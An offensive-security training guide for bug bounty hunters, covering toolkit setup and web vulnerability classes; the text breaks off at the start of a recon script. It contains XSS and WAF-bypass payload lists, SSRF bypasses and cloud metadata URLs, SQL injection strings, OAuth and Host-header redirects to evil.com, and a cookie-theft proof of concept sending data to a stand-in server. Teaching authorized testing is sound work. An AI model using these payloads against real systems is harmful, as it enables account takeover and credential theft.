

# OPERATION APEX HUNTER: The 14-Day Offensive Security Masterclass

## From Zero to Elite Bug Bounty Hunter — Full Execution Blueprint

---

# PHASE 0: PHILOSOPHICAL FOUNDATION (Read Before Day 1)

## Why Most Hunters Fail

99% of bug bounty hunters submit XSS on contact forms and wonder why they earn nothing. They fail because they think in **exploits** instead of **systems**. Samip Aryal didn't find Meta account takeovers by running scanners. He understood how Facebook's authentication *thinks*—its state machines, its trust boundaries, its assumptions. Then he found where those assumptions broke.

Your competitive advantage isn't tools. It's **architectural reasoning**—the ability to look at a system and ask: *"What did the developer assume would never happen?"*

## The Logic-First Doctrine

```
EVERY vulnerability is a violated assumption.

- SQLi: "The developer assumed input would never contain SQL syntax."
- IDOR: "The developer assumed users would only access their own objects."
- ATO: "The developer assumed the password reset token couldn't be predicted."
- SSRF: "The developer assumed internal URLs would never be requested."

Your job: Find the assumption. Break the assumption. Prove the impact.
```

## The Nepali Advantage

Nepal's bug bounty community (Bugv, CryptoGen Nepal, Bug Bounty Nepal) is small but disproportionately elite. Why? Because hunters here develop *depth* over *breadth*. While Western hunters spray Burp scans across 500 targets, Nepali hunters like Samip and Naresh spend weeks understanding a single application's logic. This deep-dive methodology is what finds P1s.

---

# SECTION 1: THE COMPLETE TOOLKIT (2025 Stack)

## 1.1 Hardware Requirements

```
MINIMUM VIABLE SETUP:
- Any laptop with 8GB+ RAM (16GB preferred)
- 50GB free disk space
- Stable internet (for target interaction)
- Second monitor (phone/tablet works—you need parallel reference)

OPTIMAL:
- 16GB+ RAM laptop
- External SSD for VM snapshots
- Dedicated Android device for mobile app testing
```

## 1.2 Operating System Setup

### Primary: Kali Linux 2025 (or latest rolling release)

```bash
# Option A: Native dual-boot (RECOMMENDED for performance)
# Download from https://www.kali.org/get-kali/
# Use Rufus/Balena Etcher to create bootable USB
# Allocate minimum 80GB partition

# Option B: WSL2 on Windows (acceptable starting point)
wsl --install -d kali-linux

# Option C: VirtualBox/VMware (if you need Windows apps too)
# Allocate 4GB+ RAM, 60GB+ disk, enable nested virtualization
```

### Post-Install Essential Configuration:

```bash
# Update everything
sudo apt update && sudo apt full-upgrade -y

# Install essential packages
sudo apt install -y git curl wget python3-pip golang-go \
  default-jdk ruby-full docker.io docker-compose \
  chromium firefox-esr net-tools dnsutils whois \
  jq tmux zsh neovim

# Set up Go environment (critical—most recon tools are Go-based)
echo 'export GOPATH=$HOME/go' >> ~/.zshrc
echo 'export PATH=$PATH:$GOPATH/bin:/usr/local/go/bin' >> ~/.zshrc
source ~/.zshrc

# Install Oh My Zsh for productivity
sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)"

# Create organized workspace
mkdir -p ~/bounty/{tools,targets,reports,wordlists,nuclei-templates,notes}
```

## 1.3 The Complete Tool Arsenal

### TIER 1: Proxy & Interception (YOUR PRIMARY WEAPON)

```bash
# Burp Suite Community Edition (FREE — start here)
# Download from https://portswigger.net/burp/communitydownload
# This is your #1 tool. You will live inside Burp Suite.

# Caido (Modern alternative/complement to Burp — Rust-based, fast)
# Download from https://caido.io/
# Better for API testing and workflow automation

# mitmproxy (for mobile app traffic interception)
pip3 install mitmproxy
```

**Burp Suite Configuration for Bug Bounty:**
```
1. Target → Scope: Add your target domains
2. Proxy → Options → Match and Replace:
   - Remove security headers that interfere with testing
3. Proxy → HTTP History → Filter: Show only in-scope items
4. Extensions to install via BApp Store:
   - Autorize (IDOR/authorization testing — CRITICAL)
   - Logger++ (enhanced logging)
   - Param Miner (hidden parameter discovery)
   - Backslash Powered Scanner (advanced injection detection)
   - JSON Beautifier
   - JWT Editor
   - Hackvertor (encoding/decoding Swiss Army knife)
   - Active Scan++ 
   - Software Vulnerability Scanner
   - Turbo Intruder (for race conditions)
   - Upload Scanner
   - Collaborator Everywhere
```

### TIER 2: Reconnaissance Framework

```bash
# Subdomain Enumeration
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
go install -v github.com/owasp-amass/amass/v4/...@master
go install -v github.com/tomnomnom/assetfinder@latest
go install github.com/d3mondev/puredns/v2@latest

# DNS Resolution & Probing
go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
sudo apt install -y massdns

# URL & Endpoint Discovery
go install github.com/tomnomnom/waybackurls@latest
go install github.com/lc/gau/v2/cmd/gau@latest
go install github.com/jaeles-project/gospider@latest
go install github.com/hakluke/hakrawler@latest
pip3 install waymore

# Parameter Discovery
go install github.com/tomnomnom/unfurl@latest
go install github.com/s0md3v/Arjun@latest  # pip3 install arjun
go install github.com/tomnomnom/qsreplace@latest

# JavaScript Analysis (GOLDMINE for secrets & endpoints)
go install github.com/003random/getJS/v2@latest
pip3 install LinkFinder
go install github.com/BishopFox/jsluice/cmd/jsluice@latest

# Technology Fingerprinting
go install -v github.com/projectdiscovery/wappalyzergo/cmd/update-fingerprints@latest
# Also use Wappalyzer browser extension

# Screenshot & Visual Recon
go install github.com/sensepost/gowitness@latest

# Wordlists (ESSENTIAL)
cd ~/bounty/wordlists
git clone https://github.com/danielmiessler/SecLists.git
git clone https://github.com/assetnote/wordlists.git assetnote-wordlists
wget https://wordlists-cdn.assetnote.io/data/manual/best-dns-wordlist.txt
```

### TIER 3: Vulnerability Scanning & Detection

```bash
# Nuclei (template-based vulnerability scanner — YOUR SECOND PRIMARY WEAPON)
go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
nuclei -update-templates

# Custom template repositories
cd ~/bounty/nuclei-templates
git clone https://github.com/projectdiscovery/nuclei-templates.git official
git clone https://github.com/pikpikcu/nuclei-templates.git community1
git clone https://github.com/geeknik/the-hierarchical-threat-model.git

# Nikto (legacy but still useful for quick web server scanning)
sudo apt install -y nikto

# Dalfox (XSS scanner — best in class)
go install github.com/hahwul/dalfox/v2@latest

# SQLMap (SQL injection — use ONLY after manual confirmation)
sudo apt install -y sqlmap

# CRLFuzz
go install github.com/dwisiswant0/crlfuzz/cmd/crlfuzz@latest

# Corsy (CORS misconfiguration)
pip3 install corsy
```

### TIER 4: Specialized Tools

```bash
# Authorization/Access Control
# Autorize Burp Extension (installed above)

# Cloud Security
pip3 install awscli
go install github.com/sa7mon/S3Scanner@latest
pip3 install cloudflair

# Mobile Application Testing
sudo apt install -y apktool jadx adb
pip3 install frida-tools objection
# For iOS: use Hopper Disassembler or Ghidra

# API Testing  
sudo apt install -y postman  # or use Insomnia
pip3 install mitmproxy2swagger

# Git/Secret Scanning
go install github.com/trufflesecurity/trufflehog/v3@latest
go install github.com/gitleaks/gitleaks/v8/cmd/gitleaks@latest
pip3 install git-dumper

# Race Condition Testing
# Turbo Intruder (Burp extension — installed above)

# GraphQL Testing
pip3 install graphqlmap
# Also: InQL Burp extension

# Prototype Pollution
# Use browser DevTools + manual testing

# SSRF Testing
go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest
# Also use Burp Collaborator
```

### TIER 5: AI-Augmented Hunting (2025 Meta)

```
# Use these for UNDERSTANDING, not for auto-exploitation

1. Claude / ChatGPT:
   - "Explain how OAuth 2.0 PKCE works and common implementation flaws"
   - "Review this HTTP response for security misconfigurations"
   - "Generate a Nuclei template for detecting [specific vuln pattern]"
   - "Explain this JavaScript code's authentication flow"

2. GitHub Copilot (in VS Code):
   - Writing custom Python/Go exploitation scripts
   - Building automation pipelines
   - Creating custom wordlists from patterns

3. Semgrep (AI-powered code analysis):
   pip3 install semgrep
   # Use for open-source target code review

4. AI-powered Recon Automation:
   # Build custom pipelines that use LLMs to:
   - Classify discovered endpoints by vulnerability likelihood
   - Analyze JavaScript for sensitive data flows
   - Generate targeted fuzzing payloads based on context
```

### Browser Extensions (Chrome/Firefox):

```
MANDATORY:
- FoxyProxy (proxy switching)
- Wappalyzer (technology detection)
- Cookie-Editor
- HackBar (quick encoding/testing)
- DotGit (exposed .git detection)
- Retire.js (outdated JS library detection)
- Trufflehog (secret detection in pages)
```

---

# SECTION 2: FOUNDATIONAL KNOWLEDGE (The "Granular Middle Ground")

## 2.1 How the Web Actually Works

### HTTP Protocol — Deep Understanding

```
Every web interaction is an HTTP conversation. You MUST understand this at packet level.

REQUEST STRUCTURE:
┌─────────────────────────────────────────────────┐
│ POST /api/v2/user/settings HTTP/1.1             │  ← Request Line
│ Host: www.target.com                            │  ← Headers
│ Cookie: session=abc123; csrf_token=xyz789       │
│ Content-Type: application/json                  │
│ Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...  │
│ X-Forwarded-For: 127.0.0.1                      │
│ Origin: https://www.target.com                  │
│                                                 │
│ {"email":"new@email.com","role":"admin"}         │  ← Body
└─────────────────────────────────────────────────┘

RESPONSE STRUCTURE:
┌─────────────────────────────────────────────────┐
│ HTTP/1.1 200 OK                                 │  ← Status Line
│ Content-Type: application/json                  │  ← Headers
│ Set-Cookie: session=def456; Secure; HttpOnly    │
│ X-Content-Type-Options: nosniff                 │
│ Content-Security-Policy: default-src 'self'     │
│ Access-Control-Allow-Origin: https://target.com │
│                                                 │
│ {"status":"success","user_id":1337}             │  ← Body
└─────────────────────────────────────────────────┘
```

**Critical HTTP Methods:**
```
GET     — Retrieve data (should be idempotent, no side effects)
POST    — Submit data (creates/modifies resources)
PUT     — Replace entire resource
PATCH   — Partial update
DELETE  — Remove resource
OPTIONS — CORS preflight / method enumeration
HEAD    — Like GET but no body (info leak testing)
TRACE   — Echo request back (XST attacks, usually disabled)

BUG HUNTING INSIGHT: Try changing methods. A POST endpoint that 
rejects your request might accept the same data via PUT or PATCH 
with different authorization checks. This is called HTTP Method 
Override and it's a real vulnerability class.
```

**HTTP Status Codes That Matter for Hunting:**
```
200 OK          — Normal response
201 Created     — Resource created (watch for IDOR in response)
301/302         — Redirect (open redirect potential)
400 Bad Request — Your input caused an error (potential injection point)
401 Unauthorized — Auth required (but is it enforced on ALL endpoints?)
403 Forbidden   — Access denied (can you bypass? Method change? Path traversal?)
404 Not Found   — But does the response DIFFER for valid vs invalid resources? (enumeration)
405 Method Not Allowed — Try other methods
429 Too Many    — Rate limiting (can you bypass? Headers? Different endpoints?)
500 Server Error — YOUR BEST FRIEND. This means you broke something. Investigate WHY.
502/503         — Backend issues (potential SSRF confirmation)
```

### DNS — The Foundation of Recon

```
DNS is how domain names resolve to IP addresses.
Understanding DNS record types is CRITICAL for recon.

A Record:     domain.com → 93.184.216.34 (IPv4)
AAAA Record:  domain.com → 2606:2800:220:1:... (IPv6)
CNAME Record: blog.domain.com → domain.wordpress.com (alias — SUBDOMAIN TAKEOVER!)
MX Record:    domain.com → mail.domain.com (email servers — phishing scope)
TXT Record:   domain.com → "v=spf1 include:..." (SPF, DKIM, DMARC — info leak)
NS Record:    domain.com → ns1.provider.com (nameservers — zone transfer?)
SOA Record:   domain.com → primary NS + admin email (info leak)
SRV Record:   _sip._tcp.domain.com → service locations (hidden services)

SUBDOMAIN TAKEOVER THEORY:
If blog.target.com has a CNAME pointing to target.github.io,
and target.github.io doesn't exist (404/no such host),
you can claim that GitHub Pages name and serve your own content
on blog.target.com. This is a valid P2/P3 vulnerability.

Check with:
$ dig blog.target.com CNAME
$ curl -I https://blog.target.com  # Look for "NoSuchBucket", "There isn't a GitHub Pages site here", etc.
```

### TLS/SSL

```
TLS encrypts HTTP traffic (HTTPS).

KEY CONCEPTS:
- Certificate = proves server identity
- Certificate Transparency (CT) logs = PUBLIC record of all issued certs
  → This is a RECON GOLDMINE. Every subdomain that gets a cert is logged.
  → Use crt.sh: https://crt.sh/?q=%.target.com

- Certificate pinning (mobile apps) = prevents MITM
  → Must bypass for mobile app testing (Frida/Objection)

- TLS version matters:
  → TLS 1.0/1.1 = deprecated, potential finding (low severity)
  → TLS 1.2 = standard
  → TLS 1.3 = latest, most secure
```

## 2.2 Authentication & Session Management

This is where the BIG MONEY bugs live. Master this section completely.

### Session Management Deep Dive

```
HOW SESSIONS WORK:

1. User logs in with credentials
2. Server creates a session, stores it server-side
3. Server sends session identifier to client (usually via Set-Cookie)
4. Client sends session ID with every request
5. Server looks up session data using the ID

SESSION ID IN COOKIES:
Set-Cookie: session=a3f4b2c1d5e6; Secure; HttpOnly; SameSite=Strict; Path=/

Cookie Flags (SECURITY CRITICAL):
- Secure:    Only sent over HTTPS (prevents sniffing on HTTP)
- HttpOnly:  JavaScript can't access it (prevents XSS session theft)
- SameSite:  Controls cross-origin sending:
    Strict: Never sent cross-origin (strongest CSRF protection)
    Lax:    Sent on top-level navigations (default in modern browsers)
    None:   Always sent (requires Secure flag) — CSRF potential!
- Domain:    Which domains receive the cookie
- Path:      Which paths receive the cookie
- Expires/Max-Age: When the cookie dies

BUG HUNTING:
□ Is the session ID sufficiently random? (entropy analysis)
□ Does it change after login? (session fixation)
□ Does it properly invalidate on logout? (session persistence)
□ Is it exposed in URLs? (referrer header leak)
□ Missing Secure flag? (network sniffing)
□ Missing HttpOnly? (XSS → session theft)
□ SameSite=None without justification? (CSRF potential)
```

### JWT (JSON Web Tokens) — A Goldmine for Bugs

```
JWT STRUCTURE:
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiam9obiIsInJvbGUiOiJ1c2VyIn0.signature
[   HEADER (Base64)  ].[        PAYLOAD (Base64)        ].[SIGNATURE]

HEADER: {"alg":"HS256","typ":"JWT"}
PAYLOAD: {"user":"john","role":"user","exp":1735689600}
SIGNATURE: HMACSHA256(base64(header) + "." + base64(payload), secret)

COMMON JWT VULNERABILITIES:

1. Algorithm Confusion (alg: none)
   Change header to {"alg":"none"} and remove signature
   → Server might accept unsigned token
   
2. Algorithm Switch (RS256 → HS256)
   If server uses RS256 (asymmetric), switch to HS256 (symmetric)
   Sign with the PUBLIC key as the HMAC secret
   → Server uses public key to verify HMAC = valid signature
   
3. Weak Secret
   Use hashcat/john to brute-force HS256 secrets:
   $ hashcat -a 0 -m 16500 jwt.txt /path/to/wordlist.txt
   $ john jwt.txt --wordlist=/path/to/wordlist.txt --format=HMAC-SHA256
   
4. Key ID (kid) Injection
   Header: {"alg":"HS256","kid":"../../dev/null"}
   → Signs with empty file as key = known key
   → kid might also be injectable for SQLi/path traversal
   
5. JWK/JKU Header Injection
   Provide your own signing key via jwk header parameter
   or point jku to your own server hosting your public key
   
6. Payload Manipulation
   After any of the above, change payload:
   {"user":"john","role":"admin","user_id":1}
   
TOOLS: jwt.io (decoder), jwt_tool (Python), JWT Editor (Burp extension)
```

### OAuth 2.0 — Where Samip Aryal Found His Meta Bugs

```
OAuth 2.0 FLOW (Authorization Code Grant):

User ──→ Client App ──→ Authorization Server ──→ Resource Server
                              (Meta/Google)

STEP BY STEP:

1. User clicks "Login with Facebook"
2. Client redirects to:
   https://facebook.com/oauth/authorize?
     client_id=APP_ID&
     redirect_uri=https://app.com/callback&
     response_type=code&
     scope=email,profile&
     state=RANDOM_CSRF_TOKEN

3. User authorizes the app on Facebook
4. Facebook redirects to:
   https://app.com/callback?code=AUTH_CODE&state=RANDOM_CSRF_TOKEN

5. Client exchanges AUTH_CODE for access_token (server-side)
6. Client uses access_token to access user data

CRITICAL VULNERABILITY POINTS:

A) redirect_uri Manipulation (MOST COMMON HIGH-SEVERITY BUG):
   Original: redirect_uri=https://app.com/callback
   Attack:   redirect_uri=https://evil.com/steal
   
   Bypass techniques when validation exists:
   - https://app.com/callback@evil.com
   - https://app.com/callback/../../../evil.com
   - https://app.com/callback%0d%0aLocation:%20evil.com
   - https://app.com/callback?next=https://evil.com
   - https://app.com.evil.com
   - https://app.com/callback#@evil.com
   - Using open redirect on app.com to chain:
     redirect_uri=https://app.com/redirect?url=https://evil.com
   
   IMPACT: Steal authorization code → exchange for access token → ACCOUNT TAKEOVER

B) State Parameter Missing/Predictable:
   No state parameter = CSRF on OAuth login
   → Attacker can force victim to log into attacker's account (login CSRF)
   → Or link attacker's social account to victim's main account

C) Scope Escalation:
   Request scope=email but get access to all data
   Or add extra scopes the app shouldn't have

D) Token Leakage:
   - Access token in URL fragment (#access_token=...)
   - Token in referrer header when page has external links
   - Token logged in browser history
   - Token in response_type=token (implicit flow) — deprecated for this reason

E) Race Condition on Code Exchange:
   Authorization code should be single-use
   → Use Turbo Intruder to exchange same code multiple times
   → Might get multiple access tokens

THIS IS EXACTLY THE CLASS OF BUGS THAT GOT SAMIP ARYAL INTO META'S HALL OF FAME.
The key insight: OAuth is a state machine. Every state transition is an attack surface.
```

### Password Reset Flow Vulnerabilities

```
TYPICAL FLOW:
1. User requests reset → server generates token → sends email with link
2. User clicks link → server validates token → allows password change
3. Token is invalidated

ATTACK SURFACE:

A) Token Predictability:
   - Is the token sequential? (user1 gets token ABC, user2 gets ABD)
   - Is it based on timestamp? (generate at known time → predict token)
   - Is it based on user data? (MD5 of username + timestamp)
   - Short token? (brute-forceable)
   
B) Token Not Invalidated:
   - Can you use the same token twice?
   - Does requesting a new token invalidate the old one?
   - Does changing the password invalidate existing tokens?
   
C) Host Header Injection (CRITICAL — COMMON P1):
   POST /forgot-password HTTP/1.1
   Host: evil.com                    ← INJECTED
   
   If the server uses the Host header to build the reset link:
   "Click here: https://evil.com/reset?token=abc123"
   → User clicks → token sent to attacker → ACCOUNT TAKEOVER
   
   Variations:
   - X-Forwarded-Host: evil.com
   - X-Host: evil.com
   - Forwarded: host=evil.com
   - Use both: Host: target.com\r\nX-Forwarded-Host: evil.com

D) Response Manipulation:
   - Does the reset token appear in the HTTP response? (no email needed)
   - Does the API response differ for valid vs invalid emails? (user enumeration)
   
E) Rate Limiting Bypass on Token Brute-force:
   If token is 4-6 digits (OTP):
   - Try from multiple IPs
   - Add X-Forwarded-For: random_ip headers
   - Try different API versions (/v1/ vs /v2/)
   - Use parameter pollution: token=1234&token=5678
   - Change request format: JSON → form-data → XML
   
F) Token Leaked in Referrer:
   Reset page has external resources (analytics, CDN)
   → Token in URL → sent in Referer header to third parties

THIS CLASS OF VULNERABILITY IS THE #1 SOURCE OF ACCOUNT TAKEOVER REPORTS.
```

## 2.3 Authorization & Access Control

```
AUTHORIZATION vs AUTHENTICATION:
- Authentication = "Who are you?" (login)
- Authorization = "What can you do?" (permissions)

Most developers handle authentication correctly but FAIL at authorization.

TYPES OF ACCESS CONTROL BUGS:

1. IDOR (Insecure Direct Object Reference) — YOUR BREAD AND BUTTER
   
   Definition: Accessing another user's data by changing an identifier
   
   Example:
   GET /api/user/profile?id=1337    ← Your profile
   GET /api/user/profile?id=1338    ← Someone else's profile (BUG!)
   
   Where to find IDORs:
   - URL path: /api/users/123/documents
   - Query parameters: ?user_id=123&doc_id=456
   - Request body: {"account_id": 123}
   - Headers: X-User-ID: 123
   - Cookies: user=123
   
   IDOR Bypass Techniques:
   - Numeric increment: 123 → 124
   - UUID guessing (if leaked elsewhere in the app)
   - Hash-based IDs: Try MD5/SHA1 of sequential numbers
   - Parameter pollution: id=your_id&id=victim_id
   - Change HTTP method: GET works but POST bypasses auth check
   - Wrap in array: {"id": 123} → {"id": [123]}
   - Change content type: JSON → XML
   - Add .json extension: /users/123 → /users/123.json
   - API version switching: /v1/ might have weaker controls than /v3/
   - HPP (HTTP Parameter Pollution): 
     /api/delete?id=your_id vs /api/delete?id=your_id&id=victim_id
   
   SEVERITY MATTERS:
   - Read someone's public profile = P5 (not a bug)
   - Read someone's private messages = P2
   - Modify someone's account settings = P1-P2
   - Delete someone's account = P1

2. Broken Function-Level Authorization (BFLA)
   
   Regular user accessing admin functions:
   GET /admin/dashboard     → 403 Forbidden
   GET /api/admin/users     → 200 OK + all user data (BUG!)
   POST /api/admin/user/delete → 200 OK (BUG!)
   
   The frontend hides the admin panel, but the API doesn't check roles.
   
   Discovery method:
   - Read JavaScript files for hidden API endpoints
   - Check for /admin, /internal, /debug, /api/v1/admin paths
   - Observe admin endpoints in documentation
   - Use the app as admin (if possible) then replay as regular user

3. Broken Object-Level Authorization (BOLA)
   
   Same as IDOR but OWASP's preferred term. 
   Specifically: accessing objects belonging to other users.
   
   Test with Autorize Burp extension:
   - Browse as User A (admin/privileged user)
   - Autorize automatically replays every request as User B (low-privilege)
   - Highlights where User B gets the same 200 OK response
   
4. Privilege Escalation
   
   Horizontal: User A accesses User B's data (same privilege level)
   Vertical: Regular user gains admin access
   
   Common vectors:
   - Hidden role parameter: POST /register {"username":"x","role":"admin"}
   - Mass assignment: The API accepts more fields than the form shows
   - JWT role manipulation (after exploiting JWT vuln)
   - Cookie-based roles: role=user → role=admin
```

## 2.4 Injection Vulnerabilities

### Cross-Site Scripting (XSS) — Deeper Than You Think

```
XSS TYPES:

1. Reflected XSS:
   Input → immediately reflected in response
   https://target.com/search?q=<script>alert(1)</script>
   
2. Stored XSS:
   Input → stored in database → served to other users
   Profile name: <script>alert(1)</script>
   → Every user viewing your profile gets XSSed
   
3. DOM-based XSS:
   Input → processed by client-side JavaScript
   No server interaction — the DOM manipulation IS the vulnerability
   
   Common DOM sinks:
   - document.write()
   - innerHTML
   - eval()
   - setTimeout/setInterval with string args
   - location.href/assign/replace
   - jQuery: $(), .html(), .append()
   
   Common DOM sources:
   - location.hash
   - location.search
   - document.referrer
   - window.name
   - postMessage data

XSS FILTER BYPASS TECHNIQUES (Progressive Difficulty):

Level 1: Basic
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

Level 2: Attribute context escape
" onmouseover="alert(1)
' onfocus='alert(1)' autofocus='

Level 3: Tag restrictions
<img src=x onerror=alert(1)>          (if <script> is blocked)
<svg/onload=alert(1)>                 (no spaces needed)
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<video><source onerror=alert(1)>

Level 4: Keyword bypasses
<script>alert`1`</script>             (template literals, no parens)
<img src=x onerror=alert&lpar;1&rpar;> (HTML entities)
<img src=x onerror=\u0061lert(1)>     (Unicode escapes)
<img src=x onerror=eval(atob('YWxlcnQoMSk='))> (Base64 encoded)
<img src=x onerror=top['al'+'ert'](1)> (string concatenation)

Level 5: WAF bypasses
<svg/onload=self['aler'+'t'](document['dom'+'ain'])>
<img src=x onerror=window['alert'](1)>
<svg><script>alert&#40;1&#41;</script></svg> (HTML entities in SVG)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcLiCk=alert() )//

Level 6: Mutation XSS (browser parsing quirks)
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<svg></p><style><g/onload=alert(1)></style>

IMPACT ESCALATION (Critical for Payouts):
Don't just alert(1). Prove real impact:
- document.cookie → session theft → account takeover
- Keylogging on login page
- Defacing admin panel
- Stealing CSRF tokens to perform actions
- Extracting sensitive data visible to the victim

WRITE THIS POC:
fetch('https://YOUR-SERVER.com/steal?cookie='+document.cookie)
→ If HttpOnly prevents cookie theft, demonstrate other impact:
fetch('/api/user/settings', {method:'PUT',headers:{'Content-Type':'application/json'},
body:JSON.stringify({email:'attacker@evil.com'})})
→ This changes the victim's email via XSS → password reset → ATO
```

### Server-Side Request Forgery (SSRF)

```
SSRF = Making the SERVER send HTTP requests to locations the ATTACKER chooses

WHY IT'S CRITICAL:
- Access internal services (databases, admin panels, cloud metadata)
- Read cloud credentials from metadata endpoints
- Scan internal network
- Sometimes achieve RCE

COMMON INJECTION POINTS:
- URL parameters: ?url=https://internal-service
- Webhook URLs: Slack/Discord integration URLs
- PDF generators: Give it a URL to render
- Image/file upload from URL: "Upload from URL" features
- API integrations: Any place the app fetches external resources
- SVG/XML uploads: Can contain external entity references

EXPLOITATION:

1. Cloud Metadata (CRITICAL — leads to full infrastructure compromise):
   
   AWS:
   http://169.254.169.254/latest/meta-data/
   http://169.254.169.254/latest/meta-data/iam/security-credentials/
   → Returns temporary AWS credentials (AccessKeyId, SecretAccessKey, Token)
   → These credentials can access S3, EC2, databases, EVERYTHING
   
   GCP:
   http://metadata.google.internal/computeMetadata/v1/
   Headers required: Metadata-Flavor: Google
   
   Azure:
   http://169.254.169.254/metadata/instance?api-version=2021-02-01
   Headers required: Metadata: true

2. Internal Service Access:
   http://localhost:8080/admin
   http://127.0.0.1:3000/internal-api
   http://[::1]:80/  (IPv6 localhost)
   http://0.0.0.0/
   http://0177.0.0.1/  (octal)
   http://2130706433/  (decimal)
   http://0x7f000001/  (hex)

3. SSRF Bypass Techniques:
   - URL encoding: http://%31%32%37%2e%30%2e%30%2e%31
   - Double encoding: %2531%2532%2537...
   - DNS rebinding: Register domain that resolves to 127.0.0.1
   - Redirect: Your server returns 302 → http://127.0.0.1
   - CRLF in URL: http://allowed.com%0d%0aHost:%20127.0.0.1
   - Parser differential: http://allowed.com@127.0.0.1
   - IPv6 embedding: http://[0:0:0:0:0:ffff:127.0.0.1]
   - Short URL services: Redirect through bit.ly etc.

USE interactsh-client OR Burp Collaborator TO CONFIRM BLIND SSRF:
$ interactsh-client
→ Gives you a unique URL like abc123.oast.fun
→ If the server hits your URL, you get a callback notification
→ Confirms the SSRF even without seeing the response
```

### SQL Injection (Still Exists in 2025)

```
BASICS:
Application takes user input and puts it directly into SQL query:

SELECT * FROM users WHERE username = '[USER_INPUT]' AND password = '[USER_INPUT]'

If input is: admin' OR '1'='1' --
Query becomes: SELECT * FROM users WHERE username = 'admin' OR '1'='1' --' AND password = ''
→ Always true → bypasses authentication

DETECTION:
1. Submit a single quote (') and look for SQL errors
2. Submit: ' OR '1'='1 and ' OR '1'='2 — compare responses
3. Time-based: ' OR SLEEP(5)-- → response delayed by 5 seconds
4. Use SQLMap ONLY after manual confirmation:
   sqlmap -u "https://target.com/page?id=1" --batch --risk=1 --level=1

TYPES:
- In-band (Classic): Data in the HTTP response
- Error-based: SQL errors reveal data  
- Blind Boolean: True/false responses differ
- Blind Time-based: SLEEP() delays confirm injection
- Out-of-band: Data sent to external server (DNS/HTTP)

MODERN SQLI IS RARE IN BIG TARGETS but still found in:
- Legacy applications
- Smaller acquisitions of big companies
- GraphQL backends
- Search/filter functionality
- Import/export features
- Admin panels
```

## 2.5 Business Logic Vulnerabilities — THE ELITE TIER

```
Business logic bugs CANNOT be found by scanners. They require HUMAN REASONING.
This is where the $10k-$100k reports come from.

WHAT IS A BUSINESS LOGIC BUG?
The code works exactly as written, but the LOGIC is flawed.
The developer didn't anticipate a specific sequence of actions.

EXAMPLES:

1. Race Conditions (Time-of-Check to Time-of-Use — TOCTOU):
   
   SCENARIO: Apply a coupon code for 50% off
   Normal: Apply coupon → order total reduced → purchase
   Attack: Send 20 simultaneous requests to apply coupon
   Result: Coupon applied 20 times → negative price → free items
   
   OR: Transfer $100 from Account A (balance: $100) to Account B
   Attack: Send 50 simultaneous transfer requests
   Result: $5000 transferred from Account A (balance now -$4900)
   
   TOOL: Burp Suite Turbo Intruder
   ```python
   # Turbo Intruder script for race condition testing
   def queueRequests(target, wordlists):
       engine = RequestEngine(endpoint=target.endpoint,
                              concurrentConnections=50,
                              requestsPerConnection=1,
                              pipeline=False)
       for i in range(50):
           engine.queue(target.req, gate='race1')
       engine.openGate('race1')  # Release all 50 simultaneously
   
   def handleResponse(req, interesting):
       table.add(req)
   ```

2. Price Manipulation:
   - Change quantity to negative: {"qty": -1, "price": 100} → credited $100
   - Change price in request: {"item": "laptop", "price": 0.01}
   - Currency confusion: Pay in currency with favorable rounding
   - Apply coupons to already-discounted items
   - Gift card + coupon stacking beyond intended limits

3. Feature Abuse:
   - Referral bonus farming (create accounts, refer yourself)
   - Trial period extension (multiple accounts, or manipulate dates)
   - Bypassing verification steps (skip email verify by going directly to dashboard URL)
   - 2FA bypass by going to a post-auth endpoint directly
   - Bypassing payment by manipulating order flow (skip payment step)

4. State Machine Violations:
   Expected flow: Cart → Shipping → Payment → Confirmation
   Attack: Cart → Shipping → (skip Payment) → Confirmation
   How: After shipping step, directly hit the confirmation endpoint
   
   Another: Email change requires current password verification
   Attack: 
     Step 1: Start email change flow → get to verification step
     Step 2: Instead of submitting password, directly call the 
             "confirm email change" endpoint with the new email

5. Multi-Step Process Abuse:
   - Complete step 3 before step 1
   - Repeat a step that should only execute once
   - Go backwards in a flow to re-use a consumed token
   - Submit conflicting data at different steps
```

---

# SECTION 3: THE METHODOLOGY — How to Actually Hunt

## 3.1 Target Selection (Critical Decision)

```
BEGINNER TARGETS (Start Here — Week 1):
┌─────────────────────────────────────────────────────────────────┐
│ Platform    │ Why                                               │
├─────────────────────────────────────────────────────────────────┤
│ HackerOne   │ Largest platform. Start with programs that have:  │
│             │ - "Managed" badge (responsive triagers)           │
│             │ - Wide scope (*.target.com)                       │
│             │ - "Response Efficient" badge                      │
│ Bugcrowd    │ Good for beginners. VDP programs (no bounty but   │
│             │ build reputation). Then move to paid programs.     │
│ Intigriti   │ European platform, less competition               │
│ YesWeHack   │ Growing platform, good for starting               │
│ Bugv        │ Nepal-based! Build local reputation                │
└─────────────────────────────────────────────────────────────────┘

SPECIFIC STARTER PROGRAMS:
1. U.S. Department of Defense (HackerOne) — Huge scope, always accepting
2. GitHub Security (Bug Bounty) — You use it daily, you understand it
3. Shopify — Massive scope, fair payouts
4. GitLab — Open source = you can read the code
5. Any program with "*" (wildcard) scope

TARGET SELECTION CRITERIA (for maximizing P1 potential):
✓ Large attack surface (many subdomains, APIs, mobile apps)
✓ Complex business logic (e-commerce, fintech, social media)
✓ OAuth/SSO integration (authentication bugs)
✓ API-first architecture (REST/GraphQL APIs)
✓ Recently launched features (less tested)
✓ Acquisitions (new companies integrated = inconsistent security)
✗ AVOID: Tiny scope, static websites, programs with slow response
```

## 3.2 The Recon Pipeline — Automated Discovery

```bash
#!/bin/bash
# FULL RECON AUTOMATION SCRIPT
# Usage: ./recon.sh target.com

TARGET=$1
WORK_DIR=~/bounty/targets/$TARGET
mkdir -p $WORK_DIR/{subdomains,urls,screenshots,nuclei,js,params}
cd $WORK_DIR

